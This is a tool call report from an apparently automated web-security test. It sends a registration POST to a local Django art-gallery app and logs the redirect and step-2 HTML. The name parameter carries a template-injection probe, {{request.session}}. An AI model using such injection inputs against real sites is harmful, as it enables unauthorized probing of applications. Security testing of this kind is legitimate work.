# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-8
- **Identifier**: step1_submit_request_session_a
- **Call ID**: 3ELO2hBjoFX5Y3IqSs1EOkWFZZw

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: csrftoken=ug3K77x562MdgvaS3v6TWAEkJ1kt7Me8'
https: auto
keyword: csrfmiddlewaretoken
method: POST
post-params: csrfmiddlewaretoken=IRRBYXm7fcy8mqwoIZcR3MgRLEW8Bwxf2XKbVUJ2b4absLw6Bk8APcK1kv6ry8Bd&name={{request.session}}&password=SecurePass123!
redirect-times: 1
regexp-match: csrfmiddlewaretoken|sessionid
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32790/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32790/accounts/register/step1/)
[info] redirect #1 [302] -> /accounts/register/step2/
[info] request packet (299 bytes):
GET /accounts/register/step2/ HTTP/1.1
Host: 127.0.0.1:32790
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: //127.0.0.1:32790/accounts/register/step1/
Cookie: sessionid=9a9tdy6v1pjemm5rjcfpygbny74mwg9a


[info] remote 127.0.0.1:32790 is open
[info] dns: 89ns, connect: 163.109µs, server: 7.107793ms, total: 7.722146ms
[info] response: HTTP/1.1 200 OK (body size: 2021)
[info] request packet [size:299] saved to /home/djx/yakit-projects/temp/http-request-2625181300.txt
[info] response packet [size:2454] saved to /home/djx/yakit-projects/temp/http-response-1311087310.txt
[info] 1 redirects recorded, saved to /home/djx/yakit-projects/temp/http-redirect-logs-3046091201.txt
[info] response packet (2454 bytes):
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 07:42:57 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  csrftoken=egZe3DQGZwTRvZT0FhXsRk1OQfFlXUDo; expires=Thu, 27 May 2027 07:42:57 GMT; Max-Age=31449600; Path=/; SameSite=Lax
Content-Length: 2021

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Register - Step 2</title>
    <!-- Bootstrap CSS -->
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <style>
        input {
          width: 100%;
        }
        .gallery {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 20px;
            margin-top: 20px;
        }
        .gallery-item {
            border: 1px solid #ccc;
            padding: 10px;
            text-align: center;
        }
        .gallery-item img {
            max-width: 100%;
            height: auto;
        }
    </style>
    
    
</head>
<body>
        
    
<nav class="navbar navbar-dark bg-dark">
    <a class="navbar-brand" href="#">Art Gallery</a>
    <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarsExample01" aria-controls="navbarsExample01" aria-expanded="false" aria-label="Toggle navigation">
    <span class="navbar-toggler-icon"></span>
    </button>
</nav>
<div class="container mt-5">
    <div class="row justify-content-center">
        <div class="col-md-6">
            <h2>Step 2: Enter your Email</h2>
            <form method="post">
                <input type="hidden" name="csrfmiddlewaretoken" value="QQanH3y0MaEq7PiOcAKicOEGtVfPQNTeUWZrAwewBwn7sE1EHHxATYvk90K0Dxms">
                <div class="form-group">
                    <label for="id_email">Email:</label>
                    <input type="email" name="email" maxlength="320" required id="id_email">
                </div>
                <button type="submit" class="btn btn-primary">Next</button>
            </form>
        </div>
    </div>    
</div>


    <!-- Bootstrap JS and dependencies -->
    <script src="/static/js/jquery-3.5.1.slim.min.js"></script>
    <script src="/static/js/popper.min.js"></script>
    <script src="/static/js/bootstrap.min.js"></script>
</body>
</html>

[info] searching keyword pattern: csrfmiddlewaretoken
[info] keyword match:
  55 |         <div class="col-md-6">
  56 |             <h2>Step 2: Enter your Email</h2>
  57 |             <form method="post">
  58 >                 <input type="hidden" name="csrfmiddlewaretoken" value="QQanH3y0MaEq7PiOcAKicOEGtVfPQNTeUWZrAwewBwn7sE1EHHxATYvk90K0Dxms">
                                                   ^~~~~~~~~~~~~~~~~~~~                                                                         
  59 |                 <div class="form-group">
  60 |                     <label for="id_email">Email:</label>
  61 |                     <input type="email" name="email" maxlength="320" required id="id_email">

[info] searching regexp pattern: csrfmiddlewaretoken|sessionid
[info] regexp match:
  55 |         <div class="col-md-6">
  56 |             <h2>Step 2: Enter your Email</h2>
  57 |             <form method="post">
  58 >                 <input type="hidden" name="csrfmiddlewaretoken" value="QQanH3y0MaEq7PiOcAKicOEGtVfPQNTeUWZrAwewBwn7sE1EHHxATYvk90K0Dxms">
                                                   ^~~~~~~~~~~~~~~~~~~~                                                                         
  59 |                 <div class="form-group">
  60 |                     <label for="id_email">Email:</label>
  61 |                     <input type="email" name="email" maxlength="320" required id="id_email">

``````````

## STDERR

(empty)
